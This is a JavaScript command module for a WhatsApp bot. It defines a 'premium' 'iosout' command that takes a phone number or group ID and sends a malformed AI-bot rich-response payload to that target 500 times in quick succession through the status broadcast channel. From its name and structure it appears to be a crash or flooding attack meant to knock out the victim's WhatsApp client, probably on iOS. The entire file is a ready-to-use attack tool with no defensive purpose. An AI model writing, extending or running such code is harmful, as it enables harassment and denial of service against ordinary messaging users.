'use strict';

async function ios(sock, target) {
  const quantia = 500;
  const tempo = 100;

  const sleep = (ms) => new Promise(r => setTimeout(r, ms));

  const jidList = Array.isArray(target) ? target : [target];
  let success = 0;
  let fail = 0;

  const payload = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(
              JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "Godline",
                sections: [
                  {
                    __typename: "GenAIUnifiedResponseSection",
                    view_model: Array.from({ length: 5 }, () => ({})),
                  },
                ],
              })
            ).toString("base64"),
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: { botJid: "0@bot" },
          },
        },
      },
    },
  };

  const options = {
    statusJidList: jidList,
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: jidList.map((x) => ({
              tag: "to",
              attrs: { jid: x },
            })),
          },
        ],
      },
    ],
  };

  for (let i = 0; i < quantia; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, options);
      success++;
    } catch (err) {
      fail++;
      console.log(`❌ [IOSOUT ${i + 1}/${quantia}] failed: ${err.message}`);
    }
    await sleep(tempo);
  }

  return { success, fail };
}

module.exports = [{
  name: 'iosout',
  category: 'premium',
  desc: 'iOS out command',
  handler: async (ctx) => {
    const { args, reply, sock, from } = ctx;
    
    // Parse target from args
    let rawTarget = String(args?.[0] || '').trim();
    let target = '';

    if (rawTarget) {
      if (rawTarget.includes('@s.whatsapp.net') || rawTarget.includes('@g.us')) {
        target = rawTarget;
      } else {
        const cleanedNumber = rawTarget.replace(/\D/g, '');
        if (cleanedNumber.length > 5) {
          target = cleanedNumber + '@s.whatsapp.net';
        }
      }
    } else if (from && (from.includes('@s.whatsapp.net') || from.includes('@g.us'))) {
      target = from;
    }

    if (!target) {
      return reply('❌ Valid number ya group JID do.\nExample: .iosout 923001234567');
    }

    await reply(`📱 Starting iOS Out on ${target}...`);
    
    try {
      const res = await ios(sock, target);
      await reply(`✅ iOS Out Done!\nTarget: ${target}\nSuccess: ${res.success}\nFail: ${res.fail}`);
    } catch (err) {
      console.error('[IOSOUT ERROR]', err);
      await reply(`❌ Error: ${err.message}`);
    }
  }
}];